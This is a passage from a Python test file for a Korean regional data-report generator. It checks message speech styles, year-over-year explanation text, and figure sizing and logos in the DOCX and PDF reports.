    assert finish(effect_run, R, runs_dir=tmp_path, run_id="h")[0].written
    text = _docx_text(tmp_path / "h/report.docx")
    assert paper in text and screen not in text and not HAEYO.search(text), HAEYO.findall(text)


def test_화면용과_문서용이_짝인_문구는_말투가_갈린다():
    """이름이 X와 X_DOC로 짝인 문구: X는 해요체(합니다체 없음), X_DOC는 합니다체(해요체 없음).
    화면용 문구가 보고서에 그대로 들어가는 꼴을 종류째 막음 (2026-11-16)."""
    from oreum.report import messages as msg

    def strings(v) -> list[str]:
        if isinstance(v, str):
            return [v]
        if isinstance(v, dict):
            return [s for x in v.values() for s in strings(x)]
        return [s for x in v for s in strings(x)] if isinstance(v, (tuple, list)) else []

    pairs = [n[:-4] for n in dir(msg) if n.endswith("_DOC") and hasattr(msg, n[:-4])]
    assert len(pairs) >= 12, pairs
    for name in pairs:
        screen, paper = strings(getattr(msg, name)), strings(getattr(msg, name + "_DOC"))
        assert len(screen) == len(paper), name
        assert not any("니다" in s for s in screen), name
        assert not any(HAEYO.search(s) for s in paper), name


def test_전년_대비가_없는_까닭은_분석_종류에_맞게_말한다(effect_run, status_run):
    """효과 판정(예: 2025-10 사건)은 내장 데이터에 전년 10월이 있어도 «내장 데이터에 전년 같은 기간이 없어»
    라고 했음. 실제 까닭은 사건 앞 비교 기간까지 포함한 조회 기간 전체의 전년을 읽지 않아서 (2026-11-16)."""
    import dataclasses

    from oreum.pipeline import no_yoy_reason
    from oreum.report import messages as msg

    rng = effect_run.check.fetch_range
    span = dict(start=rng.start, end=rng.end)
    assert rng.start < date(2024, 11, 28)  # 사건 앞 비교 기간부터
    assert no_yoy_reason(effect_run) == msg.STATUS_NO_YOY_EFFECT.format(**span)
    assert no_yoy_reason(effect_run, doc=True) == msg.STATUS_NO_YOY_EFFECT_DOC.format(**span)
    # 현황은 전년 같은 기간까지 읽으므로, 없으면 정말 내장 데이터에 없는 것
    assert no_yoy_reason(status_run) == msg.STATUS_NO_YOY
    assert no_yoy_reason(status_run, doc=True) == msg.STATUS_NO_YOY_DOC
    # 빈 날이 까닭이면 종류와 상관없이 그 말이 먼저
    gap = dataclasses.replace(effect_run, no_yoy_gap=["추자면"])
    assert no_yoy_reason(gap) == msg.STATUS_NO_YOY_GAP.format(emds="추자면")
    assert no_yoy_reason(gap, doc=True) == msg.STATUS_NO_YOY_GAP_DOC.format(emds="추자면")


def _png_size(png: bytes) -> tuple[int, int]:
    import struct

    return struct.unpack(">II", png[16:24])


def test_표_그림의_높이는_줄_수에_맞는다():
    """2026-11-18: 두 줄짜리 «전년 같은 달 대비» 표가 다른 그림과 같은 높이(4인치)라 위아래가 비어 보였음."""
    from oreum.report import figures
    from oreum.schema.results import PctPoint

    two = figures.growth_table(
        [PctPoint(date=date(2026, 7, 1), pct=-3.7), PctPoint(date=date(2026, 8, 1), pct=-2.4)], "제목", "출처"
    )
    many = figures.text_table([["a", "1"]] * 12, ["월", "값"], "제목", "출처")
    (w2, h2), (w12, h12) = _png_size(two), _png_size(many)
    assert w2 == w12 == figures.SIZE[0] * figures.DPI  # 폭은 다른 그림과 같음 (보고서에서 같은 폭으로 넣음)
    row = figures.TABLE_ROW_H * figures.DPI
    assert h2 < figures.SIZE[1] * figures.DPI / 2  # 전에는 4인치
    assert round((h12 - h2) / row) == 10  # 줄이 늘어난 만큼만 커짐


def test_PDF_머리띠의_로고는_원래_화소_그대로_들어간다():
    """2026-11-18: 로고를 쪽 해상도(72dpi)로 다시 그려 가로 77화소로 줄어 흐렸음."""
    from oreum.report.pdf import Frame, report_pdf
    from oreum.report.render import LOGO_PATH

    logo = LOGO_PATH.read_bytes()
    pdf = report_pdf([("h1", "제목"), ("p", "본문")], Frame(kicker="오름", provider="데이터 제공", logo=logo))
    # 그림과 그 투명도 칸이 따로 들어가 두 번 나옴. 전에는 77
    assert set(re.findall(rb"/Width (\d+)", pdf)) == {str(_png_size(logo)[0]).encode()}


def test_가짜_사건_그림은_점과_막대를_한_그림에_위아래로_그린다(monkeypatch):
    """2026-11-18 사용자: 화면의 점 그림이 보고서에는 막대로만 있어 없는 것처럼 보였음. 두 장을 따로 넣지 않고
    가로축을 함께 쓰는 한 그림으로 (위의 점 바로 아래에 그 점이 든 막대)."""
    import matplotlib.pyplot as plt

    seen = {}
    real_close = plt.close

    def keep(fig):
        seen["fig"] = fig
        real_close(fig)

    monkeypatch.setattr(figures.plt, "close", keep)
    zs = [-1.2, -0.4, -0.3, 0.1, 0.2, 0.9, 1.5]
    png = figures.placebo_figure(zs, 3.0, "가짜 사건과 비교", "출처")
    assert _png_size(png)[0] == figures.SIZE[0] * figures.DPI  # 폭은 다른 그림과 같음
    top, bottom = seen["fig"].axes
    assert top.get_shared_x_axes().joined(top, bottom)  # 가로축을 함께 씀
    dots = [c for c in top.collections if len(c.get_offsets()) == len(zs)]
    assert len(dots) == 1 and sorted(float(x) for x, _ in dots[0].get_offsets()) == sorted(zs)
    assert sum(int(p.get_height()) for p in bottom.patches) == len(zs)  # 막대는 같은 점을 쌓은 것
    for ax in (top, bottom):  # 실제 사건의 세로선이 두 칸 모두에
        assert any(list(line.get_xdata()) == [3.0, 3.0] for line in ax.lines)
    assert figures.PLACEBO_NOTE in [t.get_text() for t in seen["fig"].texts]


def test_센터_데이터_보고서의_머리띠에도_로고가_들어간다(tmp_path, monthly_status):
    """2026-11-18 사용자: 허브 데이터 보고서에는 로고가 있고 센터 CSV 보고서에는 없었음 (같은 곳인데)."""
    res = render_report(_inp(monthly_status), default_rules(), tmp_path)
    head = Document(str(tmp_path / "r_test/report.docx")).sections[0].header.paragraphs[0]
    assert "제주빅데이터센터" in head.text and len(head._p.xpath(".//pic:pic")) == 1
    assert res.written


def test_현황_추이_그림의_제목은_전년_대비를_말한다(monthly_status):
    from oreum.report import messages as msg
    from oreum.report.render import _index_title

    g = monthly_status.total_growth_pct
    assert _index_title(_inp(monthly_status)) == msg.FIG_TITLE_GROWTH.format(pct=abs(g), way=msg.way(g))
    none = monthly_status.model_copy(update={"total_growth_pct": None})
    assert _index_title(_inp(none)) == msg.FIG_TITLE_TREND
